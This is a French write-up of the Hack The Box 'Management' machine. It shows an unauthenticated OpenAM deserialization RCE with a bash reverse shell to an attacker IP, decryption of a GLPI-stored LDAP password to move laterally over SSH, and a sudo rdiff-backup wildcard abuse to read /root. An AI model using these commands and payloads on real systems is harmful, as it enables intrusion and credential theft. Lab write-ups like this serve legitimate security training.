---
title: Management
category: Boot2Root
ctf: Hack The Box
date: 2026-12-01
summary: "OpenAM 16.0.5 vulnérable à CVE-2026-33439 (RCE non authentifiée), mouvement latéral via un secret GLPI déchiffré, puis root par un wildcard dans une règle sudo rdiff-backup."
tags:
  - boot2root
  - hack-the-box
  - htb
  - openam
  - deserialization
  - rce
  - glpi
  - sudo
  - privilege-escalation
lang: fr
draft: false
---

## 1. Reconnaissance

Premier scan des ports et services :

```bash
nmap -sC -sV <IP>
```

Ports ouverts :
- **22/tcp** : SSH (OpenSSH)
- **80/tcp** : HTTP, page par défaut de nginx
- **443/tcp** : HTTPS sur le domaine **management.htb**

![Scan nmap](./images/obsidian/management/management-nmap-capture.png)

Ajouter la résolution DNS dans `/etc/hosts` :

```sh
<IP> management.htb
```

### Exploration web

Le site `https://management.htb` propose un espace client qui redirige vers le sous-domaine **sso.management.htb**. Il faut aussi l'ajouter à `/etc/hosts` :

```sh
<IP> sso.management.htb
```

![Page d'accueil](./images/obsidian/management/Management-index-page-montrant-login.png)

Le sous-domaine affiche la page de connexion d'**OpenAM**, une solution IAM et de contrôle d'accès web (WebSSO).

![Page de login OpenAM](./images/obsidian/management/OpenAM-Login-page.png)

En inspectant le code source, on trouve la version **OpenAM 16.0.5**.

![Version OpenAM](./images/obsidian/management/OpenAM-version.png)

Cette version est vulnérable à **CVE-2026-33439** : exécution de code à distance (RCE) sans authentification, score CVSS **9.8**, due à une désérialisation Java non sécurisée (`CWE-502`) dans le paramètre `jato.clientSession`.

---

## 2. Accès initial : OpenAM (CVE-2026-33439)

PoC utilisé : https://github.com/infernosalex/CVE-2026-33439-Python-PoC

Confirmation de la RCE avec `id` :

```bash
python3 exploit.py --url https://sso.management.htb/openam/ui/PWResetUserValidation 'id'
```

```plaintext
uid=996(openam) gid=987(openam) groups=987(openam)
```

![RCE OpenAM](./images/obsidian/management/OpenVM-RCE.png)

Reverse shell :

```bash
# Listener
nc -lnvp 4444

# Payload
python3 exploit.py --url https://sso.management.htb/openam/ui/PWResetUserValidation 'bash -c "bash -i >& /dev/tcp/10.10.15.88/4444 0>&1" &'
```

Shell obtenu en tant que **openam**.

![Shell openam](./images/obsidian/management/openam-shell.png)

Stabiliser le shell :

```bash
# Sur la cible
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, puis sur la machine d'attaque :
stty raw -echo; fg
export TERM=xterm
```

---

## 3. Post-exploitation en tant qu'`openam`

L'énumération de `/home/` révèle le répertoire personnel de **owen**. Objectif : passer à ce compte.

Constats depuis `openam` :
- `sudo` demande un mot de passe inconnu : pas d'élévation directe.
- `/opt/openam/config/boot.json` pointe vers `/opt/openam/config/openam/.storepass`, lisible par `openam`.
- Les fichiers OpenDJ (`/opt/openam/config/opends/`) sont lisibles, mais la recherche de hachages dans `00000000.jdb` ne renvoie que des schémas et des ACL.
- `find / -writable -user owen` ne renvoie rien.
- Dans `/etc/passwd`, `owen` est le seul utilisateur interactif en dehors de `root`.

---

## 4. Mouvement latéral vers `owen`

### 4.1 Identifiants GLPI

`/opt/glpi/config/config_db.php` contient les identifiants MariaDB du compte `glpi` :

```bash
cat /opt/glpi/config/config_db.php
```

![Config GLPI](./images/obsidian/management/managemnt-glpi-config.png)

```plaintext
public $dbpassword = '8rhu0L6Pw4Y7';
public $dbdefault = 'glpidb';
```

Ce mot de passe ne fonctionne pas pour `su owen`.

### 4.2 Base de données GLPI

```bash
mysql -u glpi -p -h 127.0.0.1 glpidb
```

```sql
SHOW TABLES;
```

Deux tables utiles :
- **`glpi_users`** : 4 hachages bcrypt (`$2y$10$...`) pour `glpi`, `post-only`, `tech` et `normal`. Le cassage hors ligne est très long, je ne m'y suis pas attardé.
- **`glpi_authldaps`** : configuration de l'annuaire LDAP.

```sql
SELECT name, host, rootdn, rootdn_passwd FROM glpi_authldaps;
```

![Table glpi_authldaps](./images/obsidian/management/management-glpi_authldaps.png)

- `rootdn` : `cn=svc-glpi,ou=services,dc=management,dc=htb` (compte de service GLPI, pas un superutilisateur)
- `rootdn_passwd` : mot de passe chiffré par GLPI (base64)

```
avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==
```

### 4.3 Déchiffrement du mot de passe `svc-glpi`

La clé de chiffrement GLPI se trouve dans le même répertoire de configuration :

![Clé GLPI](./images/obsidian/management/management-glpikey.png)

`/opt/glpi/config/glpicrypt.key` est lisible par tous (`-rw-r--r--`). Le déchiffrement passe par la classe `GLPIKey` :

```php
<?php
define('GLPI_CONFIG_DIR', '/opt/glpi/config');
include '/opt/glpi/vendor/autoload.php';
echo (new GLPIKey())->decrypt('<valeur rootdn_passwd>') . "\n";
```

```bash
php /tmp/dec.php
```

Résultat : **WpczC40GhTbk**

### 4.4 Connexion en tant que `owen`

```bash
ssh owen@management.htb
# Password : WpczC40GhTbk
```

Connexion réussie avec le mot de passe déchiffré.

![Shell owen](./images/obsidian/management/management-owen-shell.png)

Le user flag est dans `/home/owen/user.txt`.

---

## 5. Escalade de privilèges vers root

### 5.1 Énumération `sudo`

```bash
sudo -l
```

```
User owen may run the following commands on management:
    (root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *
```

### 5.2 Analyse de la règle

- **`(root) NOPASSWD`** : `owen` exécute `rdiff-backup` en root, sans mot de passe.
- **`--server`** : mode serveur de `rdiff-backup`, prévu pour recevoir des commandes d'un client distant.
- **`--restrict-path /opt/backup`** et **`--restrict-mode read-only`** : les seules restrictions imposées.
- **`*`** : le wildcard autorise des arguments supplémentaires après les restrictions. Ces arguments peuvent contredire les restrictions. C'est le point faible.

### 5.3 Exploitation

Payload utilisé : l'option `--remote-schema` permet de lancer une commande arbitraire au lieu de `rdiff-backup` distant, et la sauvegarde ajoute des options qui élargissent le chemin et le mode.

```bash
rdiff-backup \
  --remote-schema "sh -c 'sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path / --restrict-mode read-write' {h}" \
  backup \
  dummy::/root \
  /tmp/root_backup
```

![Exploit rdiff-backup](./images/obsidian/management/management-rdiff-backup-exploit.png)

Le root flag est récupéré dans la sauvegarde de `/root`.

---

## 6. Récapitulatif

1. **Accès initial** : RCE sur OpenAM 16.0.5 (CVE-2026-33439) → shell en tant que `openam`.
2. **Mouvement latéral** : identifiants MariaDB dans `config_db.php` → table `glpi_authldaps` → `rootdn_passwd` chiffré → déchiffrement avec `glpicrypt.key` → connexion SSH en tant que `owen`.
3. **Escalade de privilèges** : règle `sudo` avec `rdiff-backup` et wildcard `*` → arguments supplémentaires qui contournent les restrictions `--restrict-path` et `--restrict-mode` → lecture de `/root`.

### Leçons

- Un wildcard `*` dans une règle `sudo` ouvre tout ce qui vient après : ne jamais le laisser sans contrôle.
- Les restrictions appliquées par un programme (`--restrict-*`) ne valent que si elles sont vérifiées après le parsing de tous les arguments.
- Un secret chiffré est toujours lisible si la clé l'est aussi.
